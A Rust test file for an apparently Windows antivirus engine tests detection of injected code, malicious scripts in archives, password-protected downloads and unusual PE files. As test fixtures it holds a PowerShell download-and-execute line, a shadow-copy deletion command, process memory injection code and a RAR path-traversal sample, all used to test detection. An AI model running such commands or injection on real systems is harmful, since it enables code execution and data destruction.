    let progs = BTreeMap::from([(PathBuf::from("C:/fake/unsigned.exe"), vec![child.id()])]);
    let s = sigs(Some(rules));
    let mut hits = vec![];
    for _ in 0..20 { // PowerShell takes a while to start on a busy machine
        std::thread::sleep(std::time::Duration::from_secs(1));
        hits = engine::scan_memory(&progs, &s, &AtomicBool::new(false));
        if hits.len() > 1 { break }
    }
    let _ = child.kill();
    assert_eq!(hits.iter().map(|f| (f.kind, f.name.as_str())).collect::<Vec<_>>(),
               [("suspicious", "Program file deleted while running"), ("threat", "Memory YARA: Mem_Test")]);
}

#[test]
fn injected_code_and_patched_module_in_another_process() {
    use windows_sys::Win32::System::{Diagnostics::Debug::WriteProcessMemory, Memory::*, ProcessStatus::K32EnumProcessModulesEx, Threading::*};
    let ping = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\PING.EXE");
    let spawn = || std::process::Command::new(&ping).args(["-n", "30", "127.0.0.1"]).stdout(std::process::Stdio::null()).spawn().unwrap();
    let (mut victim, mut clean) = (spawn(), spawn());
    std::thread::sleep(std::time::Duration::from_millis(500));
    // a reflectively loaded DLL: PE headers and a marker in fresh writable+executable memory
    let mut pe = vec![0u8; 4096];
    pe[..2].copy_from_slice(b"MZ");
    pe[0x3C] = 0x80;
    pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    pe[0x86] = 1; // one section
    pe[0x94] = 0xF0; // optional header size
    pe[0x188..0x18D].copy_from_slice(b".text");
    pe[0x198..0x19C].copy_from_slice(&0x200u32.to_le_bytes()); // raw size
    pe[0x19C..0x1A0].copy_from_slice(&0x200u32.to_le_bytes()); // raw offset
    pe[0x200..0x216].copy_from_slice(b"SPINY_MEM_MARKERMARKER");
    unsafe {
        let h = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, 0, victim.id());
        assert!(!h.is_null());
        let mem = VirtualAllocEx(h, std::ptr::null(), 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        assert!(!mem.is_null());
        assert!(WriteProcessMemory(h, mem, pe.as_ptr() as _, 4096, std::ptr::null_mut()) != 0);
        // hollowing-style change to ping's own image: one byte of its DOS stub text
        let (mut main, mut needed) = (std::ptr::null_mut(), 0u32);
        assert!(K32EnumProcessModulesEx(h, &mut main, size_of::<usize>() as u32, &mut needed, 3) != 0);
        let mut was = 0u32;
        assert!(VirtualProtectEx(h, main as _, 4096, PAGE_READWRITE, &mut was) != 0);
        assert!(WriteProcessMemory(h, (main as usize + 0x50) as _, b"X".as_ptr() as _, 1, std::ptr::null_mut()) != 0);
        windows_sys::Win32::Foundation::CloseHandle(h);
    }
    let rules = r#"rule Mem_Test { strings: $a = "SPINY_MEM_MARKERMARKER" condition: $a }"#;
    // ping is signed by Windows: only its suspicious regions are read
    let progs = BTreeMap::from([(ping.clone(), vec![victim.id(), clean.id()])]);
    let hits = engine::scan_memory(&progs, &sigs(Some(rules)), &AtomicBool::new(false));
    let (_, _) = (victim.kill(), clean.kill());
    let mut names: Vec<String> = hits.iter().map(|f| format!("{} {}", f.kind, f.name.to_lowercase())).collect();
    names.sort();
    let v = victim.id();
    assert_eq!(names, [
        format!("suspicious injected code in memory (pid {v})"),
        format!("suspicious module changed in memory: {} (pid {v})", ping.display().to_string().to_lowercase()),
        "threat memory yara: mem_test".to_string(),
    ], "{hits:?}");
}

#[test]
fn autostart_roundtrip() {
    sys::set_autostart(true, "SpinykitTest");
    let on = sys::get_autostart("SpinykitTest");
    sys::set_autostart(false, "SpinykitTest");
    assert!(on);
    assert!(!sys::get_autostart("SpinykitTest"));
}

/// Real download + full signature load + a scan of Program Files, printing time and peak RAM.
/// Run by hand: cargo test --release real_signatures -- --ignored --nocapture
#[test]
#[ignore]
fn real_signatures_and_ram() {
    let real = store::data_dir();
    // SPINY_REBUILD=<empty folder>: body rules compiled anew from the ClamAV databases in a copy of the signature
    // files there; a later run with the same folder reuses them, so two builds compare on the same rules
    let copy = Tmp(std::env::var("SPINY_REBUILD").map(PathBuf::from).unwrap_or_else(|_| tmp().0.clone()));
    let dir = if std::env::var("SPINY_REBUILD").is_ok() && copy.join("body-0.yrx").exists() {
        let keep = copy.0.clone();
        std::mem::forget(copy); // not deleted: the next run reuses it
        keep
    } else if std::env::var("SPINY_REBUILD").is_ok() {
        std::fs::create_dir_all(&copy.0).unwrap();
        for e in std::fs::read_dir(&real).unwrap().flatten() {
            let n = e.file_name().to_string_lossy().to_string();
            if e.path().is_file() && !n.starts_with("body-") && n != "scan.redb" && !n.starts_with("inner-") {
                std::fs::copy(e.path(), copy.join(&n)).unwrap();
            } else if n == "clamav" || n.starts_with("clam-") {
                std::fs::create_dir_all(copy.join(&n)).unwrap();
                for f in std::fs::read_dir(e.path()).unwrap().flatten().filter(|f| f.path().is_file()) {
                    std::fs::copy(f.path(), copy.join(&n).join(f.file_name())).unwrap();
                }
            }
        }
        let t0 = std::time::Instant::now();
        let (src, ok, total) = crate::clamyara::convert(&copy.join("clamav")).unwrap();
        update::save_body_rules(&copy, &src).unwrap();
        println!("rebuilt {ok} of {total} body rules in {:?}", t0.elapsed());
        let keep = copy.0.clone();
        std::mem::forget(copy);
        keep
    } else {
        real
    };
    let t0 = std::time::Instant::now();
    let meta = if std::env::var("SPINY_NO_UPDATE").is_ok() { serde_json::Value::Null } else { update::update_signatures(&dir).unwrap() };
    println!("update {:?} (peak ram {} MB): {meta}", t0.elapsed(), peak_ram_mb());
    let t0 = std::time::Instant::now();
    let s = update::load_sigs(&dir, std::env::var("SPINY_LIGHT").is_err());
    println!("load {:?}: hashes={} rules={}+{} clam={} ver={} | ram {} MB", t0.elapsed(), s.known.len(),
             s.rules.as_ref().map_or(0, |r| r.iter().len()), s.deep.iter().map(|r| r.iter().len()).sum::<usize>(), s.clam.as_ref().map_or(0, |c| c.len()), s.ver, ram_mb());
    let target = std::env::var("SPINY_SCAN").unwrap_or_else(|_| r"C:\Program Files".into());
    let cache_dir = tmp();
    let cache = Cache::open(&cache_dir.join("c.redb")).unwrap();
    let no_cache = std::env::var("SPINY_NOCACHE").is_ok(); // every file is read, as before a cache exists
    for pass in ["first", "repeat"].into_iter().take(if no_cache { 1 } else { 2 }) {
        let (stop, mut n, peak, mut found) = (AtomicBool::new(false), 0u64, std::sync::atomic::AtomicU64::new(0), 0);
        let t0 = std::time::Instant::now();
        std::thread::scope(|t| {
            t.spawn(|| while !stop.load(std::sync::atomic::Ordering::Relaxed) {
                peak.fetch_max(ram_mb(), std::sync::atomic::Ordering::Relaxed);
                std::thread::sleep(std::time::Duration::from_millis(20));
            });
            engine::scan(engine::walk(vec![target.clone().into()]), &s, Some(&cache).filter(|_| !no_cache), &HashSet::new(), &AtomicBool::new(false),
                |_, _| n += 1, |f| { found += 1; println!("  {} {} {}", f.kind, f.name, f.path); });
            stop.store(true, std::sync::atomic::Ordering::Relaxed);
        });
        println!("{pass} scan {n} files in {:?}, findings={found}, peak ram {} MB, end {} MB", t0.elapsed(), peak.into_inner(), ram_mb());
        // SPINY_PROFILE=1: where the time went, summed over all scan threads
        let mut p = std::mem::take(&mut *engine::PROFILE.lock().unwrap());
        p.sort_by_key(|e| std::cmp::Reverse(e.1));
        for (stage, ns, calls) in p {
            println!("  {stage:<24} {:>9.1} s  {calls:>8} calls", ns as f64 / 1e9);
        }
    }
}

fn peak_ram_mb() -> u64 {
    ram_mb_of(true)
}

fn ram_mb() -> u64 {
    ram_mb_of(false)
}

fn ram_mb_of(peak: bool) -> u64 {
    #[repr(C)]
    #[derive(Default)]
    struct Pmc { cb: u32, faults: u32, peak_ws: usize, ws: usize, a: usize, b: usize, c: usize, d: usize, pagefile: usize, peak_pagefile: usize }
    #[link(name = "kernel32")]
    unsafe extern "system" {
        fn GetCurrentProcess() -> *mut std::ffi::c_void;
        fn K32GetProcessMemoryInfo(p: *mut std::ffi::c_void, m: *mut Pmc, cb: u32) -> i32;
    }
    let mut m = Pmc { cb: size_of::<Pmc>() as u32, ..Default::default() };
    unsafe { K32GetProcessMemoryInfo(GetCurrentProcess(), &mut m, m.cb) };
    ((if peak { m.peak_pagefile } else { m.pagefile }) >> 20) as u64 // private bytes
}

#[test]
fn autostart_command_lines() {
    let d = tmp();
    let (a, b) = (d.join("my app.exe"), d.join("evil.dll"));
    std::fs::write(&a, b"MZ").unwrap();
    std::fs::write(&b, b"MZ").unwrap();
    assert_eq!(sys::files_in_command(&format!("\"{}\" --minimized", a.display())), [a.clone()]);
    assert_eq!(sys::files_in_command(&format!("{} --x", a.display())), [a.clone()]); // unquoted, with a space
    assert_eq!(sys::files_in_command(&format!("rundll32.exe {},Start", b.display())), [b.clone()]);
    let _ = sys::autostart_files(); // reads the real Run keys without failing
    // unsigned program in a user-writable folder → suspicious, unless ignored
    let user = PathBuf::from(std::env::var("TEMP").unwrap()).join(format!("spiny-auto-{}.exe", std::process::id()));
    std::fs::write(&user, b"MZ unsigned").unwrap();
    assert_eq!(engine::autostart_findings(&[user.clone()], &HashSet::new()).len(), 1);
    let ignored = HashSet::from([hex::encode(Sha256::digest(b"MZ unsigned"))]);
    assert!(engine::autostart_findings(&[user.clone()], &ignored).is_empty());
    std::fs::remove_file(user).unwrap();
}

#[test]
fn rules_roundtrip_in_same_process() {
    let (a, _) = update::compile_rules("rule A { strings: $a = \"aaaa\" condition: $a }");
    let (b, _) = update::compile_rules("rule B { strings: $a = \"bbbb\" condition: $a }");
    let (sa, sb) = (a.serialize().unwrap(), b.serialize().unwrap());
    let ra = yara_x::Rules::deserialize(&sa);
    let rb = yara_x::Rules::deserialize(&sb);
    assert!(ra.is_ok(), "{:?}", ra.err());
    assert!(rb.is_ok(), "{:?}", rb.err());
}

#[test]
fn malicious_script_found_inside_zip() {
    let d = tmp();
    std::fs::write(d.join("run.bat"), b"@echo off\r\nvssadmin delete shadows /all /quiet\r\n").unwrap();
    std::fs::write(d.join("pack.zip"), zip_bytes(&[("x.ps1", b"IEX (New-Object Net.WebClient).DownloadString('http://e/a')")])).unwrap();
    std::fs::write(d.join("ok.ps1"), b"Get-ChildItem").unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Script: Deletes shadow copies (ransomware)", "run.bat"),
        t("threat", "Script: Downloads and runs code", "pack.zip > x.ps1"),
    ]);
}

#[test]
fn known_folders_exist() {
    let [dl, desk, startup] = sys::known_folders().unwrap();
    assert!(dl.is_absolute() && desk.is_absolute() && startup.ends_with("Startup"), "{dl:?} {desk:?} {startup:?}");
}


/// Matches of a YARA source file (SPINY_YAR) on signed programs in System32 and Program Files, per rule.
/// Run by hand: SPINY_YAR=rules.yar cargo test --release yara_noise -- --ignored --nocapture
#[test]
#[ignore]
fn yara_noise() {
    let t = std::time::Instant::now();
    let (rules, skipped) = update::compile_rules(&std::fs::read_to_string(std::env::var("SPINY_YAR").unwrap()).unwrap());
    println!("{} rules ({skipped} skipped), compiled in {:?}", rules.iter().len(), t.elapsed());
    let mut scanner = yara_x::Scanner::new(&rules);
    let (mut counts, mut n, t) = (BTreeMap::new(), 0, std::time::Instant::now());
    for dir in [r"C:\Windows\System32", r"C:\Program Files"] {
        for e in walkdir::WalkDir::new(dir).into_iter().flatten().filter(|e| e.file_type().is_file()) {
            if e.metadata().map_or(true, |m| m.len() > 32 << 20) { continue }
            let Ok(data) = std::fs::read(e.path()) else { continue };
            n += 1;
            if let Ok(r) = scanner.scan(&data) {
                for m in r.matching_rules() {
                    let c = counts.entry(m.identifier().to_string()).or_insert((0, String::new()));
                    c.0 += 1;
                    if c.0 == 1 { c.1 = e.path().display().to_string() }
                }
            }
        }
    }
    println!("{n} files in {:?}, {} rules matched", t.elapsed(), counts.len());
    for (k, (c, ex)) in counts { println!("{c:>6} {k}: {ex}") }
}

#[test]
fn process_start_known_program_is_stopped() {
    let d = tmp();
    let exe = d.join("fake.exe");
    std::fs::copy(std::env::var("SystemRoot").unwrap() + r"\System32\ping.exe", &exe).unwrap();
    let mut s = sigs(None);
    s.known.insert(&hex::encode(Sha256::digest(std::fs::read(&exe).unwrap())), "Test-Fake");
    let mut child = std::process::Command::new(&exe).args(["-n", "30", "127.0.0.1"])
        .stdout(std::process::Stdio::null()).spawn().unwrap();
    let mut scanner = engine::Scanners::new(&s);
    let (found, stopped) = engine::check_process(child.id(), &exe, &s, &mut scanner, &mut Default::default(), &HashSet::new());
    assert!(stopped);
    assert_eq!(found.iter().map(|f| f.name.as_str()).collect::<Vec<_>>(), ["Test-Fake"]);
    assert_eq!(child.wait().unwrap().code(), Some(1)); // our exit code, not ping's
}

#[test]
fn process_start_command_line_is_flagged() {
    let ps = PathBuf::from(std::env::var("SystemRoot").unwrap() + r"\System32\WindowsPowerShell\v1.0\powershell.exe");
    // the rule text only sits in a comment, so nothing really runs
    let mut child = std::process::Command::new(&ps).args(["-NoProfile", "-Command", "Start-Sleep 30 # vssadmin delete shadows /all"])
        .stdout(std::process::Stdio::null()).spawn().unwrap();
    assert!(sys::command_line(child.id()).unwrap().contains("vssadmin delete shadows"));
    let s = sigs(None);
    let mut scanner = engine::Scanners::new(&s);
    let (found, stopped) = engine::check_process(child.id(), &ps, &s, &mut scanner, &mut Default::default(), &HashSet::new());
    assert!(found[0].name.starts_with("Script: Deletes shadow copies (ransomware) (command line: "), "{found:?}");
    assert!(stopped);
    child.wait().unwrap();
}

// WinRAR 7 archives of bad.bin (= BAD): plain, password on the data, password on the headers too
const RAR_PLAIN: &str = "526172211a0701003392b5e50a010506000501018080009e7a4e9b2302030b970004970020a5509bfa800000076261642e62696e0a03024cb94206977edd0170726574656e642074686973206973206d616c776172651d77565103050400";
const RAR_ENC: &str = "526172211a0701003392b5e50a010506000501018080003dc3077c5402033ca00004970020297aa6fa800000076261642e62696e300100030f77ec2b8abc3ebff0fbed08982a5bfb25c80febd13a2cb284ff4625e2d128761b2bd1732dfde5dacdf249b5930a03024cb94206977edd0112bfa7ea027f246098a400ad00b93a55b95ef0c7b6d596b5357cf7a05f9e665b1d77565103050400";
const RAR_HDR: &str = "526172211a070100c4a4f01721040000010fe3c7707897a945af21c0775406bac2fc782e505668f77c780f2f2a09bb464b2c56f869826560a2152f525ad131cc1a5c1125f02b8e74795ba6b510b4be06f630e102a04c98ec52504629ab0d0c73da6c602a7ce02bfd8657111230aa8b25bca4a8a028f79767d909a9ba87b1eb5319712c13c144e2d22ee2afa06486ed5bf14b52b7fbbe4d97e6838b9ed8977f1f78af4b81c804dc48ce220b7454a94df779de13a19f05c8b5be308a32fa7c1f6a1c089d6ba2a1bd0329814ff3b0036021d1e87f699e92cadc349e72c5e8db47a6d799e0d568af36e27d8afa01e0ccb5bcf1c74a1ea0524653701d48431010";

/// Packs `src/<member>` with Windows' bsdtar in the given format.
fn bsdtar(out: &Path, args: &[&str], src: &Path, member: &str) {
    let tar = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\tar.exe");
    let ok = std::process::Command::new(tar).arg("-c").args(args).arg("-f").arg(out).arg("-C").arg(src).arg(member).status().unwrap();
    assert!(ok.success(), "{args:?}");
}

#[test]
fn archives_nested_three_deep_across_formats() {
    let d = tmp();
    let src = tmp();
    // outer.zip > mid.7z > inner.zip > bad.bin, plus a docx with an embedded payload
    std::fs::write(src.join("inner.zip"), zip_bytes(&[("bad.bin", BAD)])).unwrap();
    bsdtar(&src.join("mid.7z"), &["--format=7zip"], &src, "inner.zip");
    std::fs::write(d.join("outer.zip"), zip_bytes(&[("mid.7z", &std::fs::read(src.join("mid.7z")).unwrap())])).unwrap();
    std::fs::write(d.join("r.zip"), zip_bytes(&[("x.rar", &hex::decode(RAR_PLAIN).unwrap())])).unwrap();
    std::fs::write(d.join("doc.docx"), zip_bytes(&[("word/document.xml", b"<w/>"), ("word/embeddings/oleObject1.bin", BAD)])).unwrap();
    // one level too deep: a.zip > b.zip > c.zip > d.zip > bad.bin is not opened at the last step
    let deep = ["c.zip", "b.zip", "a.zip"].iter().fold(zip_bytes(&[("bad.bin", BAD)]), |inner, n| zip_bytes(&[(n, &inner)]));
    std::fs::write(d.join("deep.zip"), deep).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Test-Bad", "doc.docx > word/embeddings/oleObject1.bin"),
        t("threat", "Test-Bad", "outer.zip > mid.7z > inner.zip > bad.bin"),
        t("threat", "Test-Bad", "r.zip > x.rar > bad.bin"),
    ]);
}

#[test]
fn more_bsdtar_formats() {
    let d = tmp();
    let src = tmp();
    std::fs::write(src.join("bad.bin"), BAD).unwrap();
    for (name, args) in [("p.img", &["--format=iso9660"][..]), ("p.cpio", &["--format=cpio"]), ("p.xar", &["--format=xar"]), ("p.tar.zst", &["--zstd"]),
                         ("p.zipx", &["--format=zip", "--options=zip:compression=store"])] {
        bsdtar(&d.join(name), args, &src, "bad.bin");
    }
    let paths: Vec<String> = run(&d, &sigs(None), None, &HashSet::new()).into_iter().map(|f| f.2).collect();
    assert_eq!(paths, ["p.cpio > bad.bin", "p.img > bad.bin", "p.tar.zst > bad.bin", "p.xar > bad.bin", "p.zipx > bad.bin"]);
}

#[test]
fn single_packed_files_are_opened() {
    let d = tmp();
    // the test text "BAD" packed by Python's lzma and bz2; .zst is a stored block, made here
    let zst = [&[0x28, 0xb5, 0x2f, 0xfd, 0x20, BAD.len() as u8, (BAD.len() << 3 | 1) as u8, (BAD.len() >> 5) as u8, 0][..], BAD].concat();
    std::fs::write(d.join("a.bin.xz"), hex::decode("fd377a585a000004e6d6b4460200210116000000742fe5a301001670726574656e642074686973206973206d616c77617265000066ad79a8130d2c5300012f17810849b11fb6f37d010000000004595a").unwrap()).unwrap();
    std::fs::write(d.join("b.bin.bz2"), hex::decode("425a68393141592653592a6028340000079180400026675c80200021a9a6834f51faa100003aa6860a1d721ab9e5383e2ee48a70a12054c05068").unwrap()).unwrap();
    std::fs::write(d.join("c.bin.zst"), &zst).unwrap();
    std::fs::write(d.join("d.zip"), zip_bytes(&[("e.bin.zst", &zst)])).unwrap();
    std::fs::write(d.join("e.tar.bin.zst"), &zst).unwrap(); // not a tar, whatever the name says
    std::fs::write(d.join("f.bin.xz"), b"not packed at all").unwrap();
    let paths: Vec<String> = run(&d, &sigs(None), None, &HashSet::new()).into_iter().map(|f| f.2).collect();
    assert_eq!(paths, ["a.bin.xz > a.bin", "b.bin.bz2 > b.bin", "c.bin.zst > c.bin", "d.zip > e.bin.zst > e.bin", "e.tar.bin.zst > e.tar.bin"]);
}

#[test]
fn virtual_disks_are_opened() {
    let d = tmp();
    for (name, image) in crate::disk::tests::images("bad.bin", BAD) {
        std::fs::write(d.join(name), &image).unwrap();
        if name == "bare.vhd" { // above the size limit other files have
            let disk = image.len() - 512;
            std::fs::write(d.join("big.vhd"), [&image[..disk], &vec![0; 65 << 20], &image[disk..]].concat()).unwrap();
            std::fs::write(d.join("in.zip"), zip_bytes(&[(name, &image)])).unwrap();
        }
    }
    std::fs::write(d.join("no.vhd"), vec![b'x'; 65 << 20]).unwrap(); // big, but no disk: not read
    let paths: Vec<String> = run(&d, &sigs(None), None, &HashSet::new()).into_iter().map(|f| f.2).collect();
    assert_eq!(paths, ["bare.vhd > docs/bad.bin", "big.vhd > docs/bad.bin", "exfat.vhd > docs/bad.bin", "fat.vhd > docs/bad.bin",
        "in.zip > bare.vhd > docs/bad.bin", "ntfs.vhdx > docs/bad.bin"]);
}

#[test]
fn rar_that_writes_outside_the_folder_is_flagged() {
    // checksum, size, kind, flags (data follows), data size, then as much of the header as is read
    let block = |kind: u8, rest: &[u8], data: &[u8]| [&[0; 4][..], &[rest.len() as u8 + 3, kind, 2, data.len() as u8], rest, data].concat();
    let rar = |stream: &[u8]| [&b"Rar!\x1a\x07\x01\0"[..], &block(2, b"a.pdf", b"text"), &block(3, &[b"STM", stream].concat(), b"more")].concat();
    let hit = |d: &[u8]| crate::docs::check(d).iter().any(|h| h.contains("outside the folder"));
    assert!(hit(&rar(br":..\..\Startup\a.lnk")));
    assert!(!hit(&rar(b":Zone.Identifier")));
    let bad = rar(br":..\a");
    (0..bad.len()).for_each(|n| { hit(&bad[..n]); }); // cut short: no panic
}

#[test]
fn blown_up_programs_and_disks_in_archives_are_seen() {
    let d = tmp();
    let packed = |name: &str, body: &[u8]| {
        let mut z = zip::ZipWriter::new(std::io::Cursor::new(vec![]));
        z.start_file(name, zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated)).unwrap();
        std::io::Write::write_all(&mut z, body).unwrap();
        z.finish().unwrap().into_inner()
    };
    let mut big = vec![0u8; 65 << 20];
    big[..2].copy_from_slice(b"MZ");
    std::fs::write(d.join("a.zip"), packed("a.exe", &big)).unwrap();
    std::fs::write(d.join("b.zip"), packed("b.bin", &big)).unwrap(); // no program's name
    let src = tmp();
    std::fs::write(src.join("a.exe"), &big).unwrap();
    bsdtar(&d.join("c.tar.xz"), &["--xz"], &src, "a.exe");
    let (_, bare) = crate::disk::tests::images("bad.bin", BAD).pop().unwrap();
    let at = bare.len() - 512;
    std::fs::write(d.join("d.zip"), packed("big.vhd", &[&bare[..at], &vec![0; 65 << 20], &bare[at..]].concat())).unwrap();
    let found: Vec<_> = run(&d, &sigs(None), None, &HashSet::new()).into_iter().map(|f| f.2).collect();
    assert_eq!(found, ["a.zip > a.exe", "c.tar.xz", "d.zip > big.vhd > docs/bad.bin"]);
}

#[test]
fn archive_that_feeds_a_program_a_disguised_script_is_flagged() {
    let d = tmp();
    let text = "x = 1; ".repeat(10_000);
    let make = |name: &str, line: &str, text: &str| std::fs::write(d.join(name), zip_bytes(&[("run.cmd", line.as_bytes()), ("a/Lua.exe", b"MZ"), ("a/log.txt", text.as_bytes())])).unwrap();
    make("a.zip", "start lua.exe log.txt", &text);
    make("b.zip", "start lua.exe", &text);
    make("c.zip", "start lua.exe log.txt", "short");
    std::fs::write(d.join("d.zip"), zip_bytes(&[("run.cmd", b"tool.exe data.csv"), ("tool.exe", b"MZ"), ("data.csv", text.as_bytes())])).unwrap(); // an ordinary tool
    let found: Vec<_> = run(&d, &sigs(None), None, &HashSet::new()).into_iter().map(|f| f.2).collect();
    assert_eq!(found, ["a.zip"]);
}

#[test]
fn small_images_with_a_planted_dll_are_flagged() {
    let d = tmp();
    let make = |name: &str, files: &[&str]| {
        let src = tmp();
        files.iter().for_each(|f| std::fs::write(src.join(f), if f.ends_with(".txt") { "text" } else { "MZ" }).unwrap());
        bsdtar(&d.join(name), &["--format=iso9660"], &src, ".");
    };
    make("a.iso", &["a.exe", "b.dll", "c.txt"]);
    make("b.iso", &["a.exe", "c.txt"]);
    make("c.iso", &["a.exe", "b.dll", "1.txt", "2.txt", "3.txt", "4.txt", "5.txt", "6.txt", "7.txt"]);
    let found: Vec<_> = run(&d, &sigs(None), None, &HashSet::new()).into_iter().filter(|f| f.1.contains("planted DLL")).map(|f| f.2).collect();
    assert_eq!(found, ["a.iso"]);
}

#[test]
fn self_extractors_are_opened() {
    let d = tmp();
    let src = tmp();
    std::fs::write(src.join("bad.bin"), BAD).unwrap();
    bsdtar(&src.join("p.7z"), &["--format=7zip"], &src, "bad.bin");
    // a real (signed) program as the stub; its certificate sits before the appended archive, as in WinRAR's SFX
    let stub = std::fs::read(PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\find.exe")).unwrap();
    for (name, archive) in [("z.exe", zip_bytes(&[("bad.bin", BAD)])), ("s.exe", std::fs::read(src.join("p.7z")).unwrap()),
                            ("r.exe", hex::decode(RAR_PLAIN).unwrap())] {
        std::fs::write(d.join(name), [&stub[..], &archive].concat()).unwrap();
    }
    // a real zip self-extractor: the zip is written after the stub, so its offsets count from the start of the .exe
    let mut cur = std::io::Cursor::new(stub.clone());
    cur.set_position(stub.len() as u64);
    let mut z = zip::ZipWriter::new(cur);
    z.start_file("bad.bin", zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored)).unwrap();
    z.write_all(BAD).unwrap();
    std::fs::write(d.join("za.exe"), z.finish().unwrap().into_inner()).unwrap();
    std::fs::write(d.join("plain.exe"), &stub).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Test-Bad", "r.exe > bad.bin"),
        t("threat", "Test-Bad", "s.exe > bad.bin"),
        t("threat", "Test-Bad", "z.exe > bad.bin"),
        t("threat", "Test-Bad", "za.exe > bad.bin"),
    ]);
}

#[test]
fn encrypted_archives_from_the_internet() {
    let d = tmp();
    let src = tmp();
    std::fs::write(src.join("bad.bin"), BAD).unwrap();
    bsdtar(&src.join("e.zip"), &["--format=zip", "--options=zip:encryption=zipcrypt", "--passphrase=secret"], &src, "bad.bin");
    let enc_zip = std::fs::read(src.join("e.zip")).unwrap();
    for (name, data) in [("e.zip", enc_zip.clone()), ("e.rar", hex::decode(RAR_ENC).unwrap()), ("h.rar", hex::decode(RAR_HDR).unwrap()),
                         ("plain.rar", hex::decode(RAR_PLAIN).unwrap()), ("local.zip", enc_zip)] {
        std::fs::write(d.join(name), data).unwrap();
        if name != "local.zip" {
            std::fs::write(format!("{}:Zone.Identifier", d.join(name).display()), "[ZoneTransfer]\nZoneId=3\n").unwrap();
        }
    }
    let name = "Password-protected archive from the internet, its contents can't be checked";
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("suspicious", name, "e.rar"), t("suspicious", name, "e.zip"), t("suspicious", name, "h.rar"),
        t("threat", "Test-Bad", "plain.rar > bad.bin"),
    ]);

    // what comes out of it is seen and checked at once
    let out = tmp();
    let (tx, rx) = crossbeam_channel::unbounded();
    sys::watch(out.to_path_buf(), true, tx);
    let end = std::time::Instant::now() + std::time::Duration::from_secs(20);
    let tar = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\tar.exe");
    let seen = loop {
        // the watcher gives no ready signal: unpack again until it reports the file
        assert!(std::process::Command::new(&tar).args(["-x", "--passphrase", "secret", "-f"]).arg(d.join("e.zip")).arg("-C").arg(&*out).status().unwrap().success());
        match rx.recv_timeout(std::time::Duration::from_millis(500)) {
            Ok(p) if p.ends_with("bad.bin") => break p,
            _ => assert!(std::time::Instant::now() < end, "not seen"),
        }
    };
    let s = sigs(None);
    let found = engine::check_file(&seen, &s, &mut engine::Scanners::new(&s), None, true, &HashSet::new(), 0).unwrap().1;
    assert!(found.iter().any(|f| f.kind == "threat" && f.name == "Test-Bad"));
}

/// A hand-built 64-bit PE: (name, characteristics, raw bytes) per section, the entry point in section `ep`,
/// no imports or resources, then `tail` appended.
fn tiny_pe(sections: &[(&str, u32, Vec<u8>)], ep: usize, tail: &[u8]) -> Vec<u8> {
    let mut f = vec![0u8; 0x400];
    f[..2].copy_from_slice(b"MZ");
    f[0x3c] = 0x40;
    f[0x40..0x44].copy_from_slice(b"PE\0\0");
    let put = |f: &mut Vec<u8>, o: usize, v: &[u8]| f[o..o + v.len()].copy_from_slice(v);
    put(&mut f, 0x44, &0x8664u16.to_le_bytes());
    put(&mut f, 0x46, &(sections.len() as u16).to_le_bytes());
    put(&mut f, 0x54, &240u16.to_le_bytes());
    let opt = 0x58;
    put(&mut f, opt, &0x20bu16.to_le_bytes());
    put(&mut f, opt + 16, &(0x1000 * (ep as u32 + 1)).to_le_bytes());
    put(&mut f, opt + 108, &16u32.to_le_bytes());
    for (i, (name, chars, raw)) in sections.iter().enumerate() {
        let s = opt + 240 + 40 * i;
        let ptr = f.len() as u32;
        put(&mut f, s, name.as_bytes());
        put(&mut f, s + 8, &(raw.len() as u32).to_le_bytes());
        put(&mut f, s + 12, &(0x1000 * (i as u32 + 1)).to_le_bytes());
        put(&mut f, s + 16, &(raw.len() as u32).to_le_bytes());
        put(&mut f, s + 20, &ptr.to_le_bytes());
        put(&mut f, s + 36, &chars.to_le_bytes());
        f.extend(raw);
    }
    f.extend(tail);
    f
}

#[test]
fn unusual_program_structure_from_the_internet() {
    let d = tmp();
    let mut x = 0x2545F4914F6CDD1Du64;
    let noise: Vec<u8> = (0..8192).map(|_| { x ^= x << 13; x ^= x >> 7; x ^= x << 17; x as u8 }).collect();
    let code = vec![0xc3u8; 512];
    let rx = 0x6000_0020; // code, read, execute
    let samples = [
        // crypted: random bytes in a nameless writable code section that holds the entry point
        ("crypted.exe", tiny_pe(&[(".text", rx, code.clone()), ("", rx | 0x8000_0000, noise.clone())], 1, b"")),
        // a dropper: an ordinary stub with a second program appended
        ("dropper.exe", tiny_pe(&[(".text", rx, code.clone())], 0, &[&b"MZ\x90\0"[..], &[0; 60], b"This program cannot be run in DOS mode", &[0; 2000]].concat())),
        // plain small program: no imports and no version info alone stay under the threshold
        ("plain.exe", tiny_pe(&[(".text", rx, code.clone())], 0, b"")),
    ];
    for (name, data) in &samples {
        let p = d.join(name);
        std::fs::write(&p, data).unwrap();
        std::fs::write(format!("{}:Zone.Identifier", p.display()), "[ZoneTransfer]\nZoneId=3\n").unwrap();
    }
    let unusual: Vec<(String, String)> = run(&d, &sigs(None), None, &HashSet::new()).into_iter()
        .filter(|f| f.1.starts_with("Unusual")).map(|f| (f.2, f.1)).collect();
    assert_eq!(unusual, [
        ("crypted.exe".into(), "Unusual program structure (score 12: no imports, entry point in the last section, packed or encrypted code, writable code section, odd section names, no version info or manifest)".into()),
        ("dropper.exe".into(), "Unusual program structure (score 7: no imports, program appended after the end, no version info or manifest)".into()),
    ]);
}

/// Memory scan of this PC's running processes with the quick scan's signatures: time, RAM and what it flags.
/// Run by hand: cargo test --release memory_scan_bench -- --ignored --nocapture
#[test]
#[ignore]
fn memory_scan_bench() {
    let sigs = update::load_sigs(&store::data_dir(), std::env::var("SPINY_LIGHT").is_err());
    let progs = sys::running_programs();
    let (t0, before, done) = (std::time::Instant::now(), ram_mb(), AtomicBool::new(false));
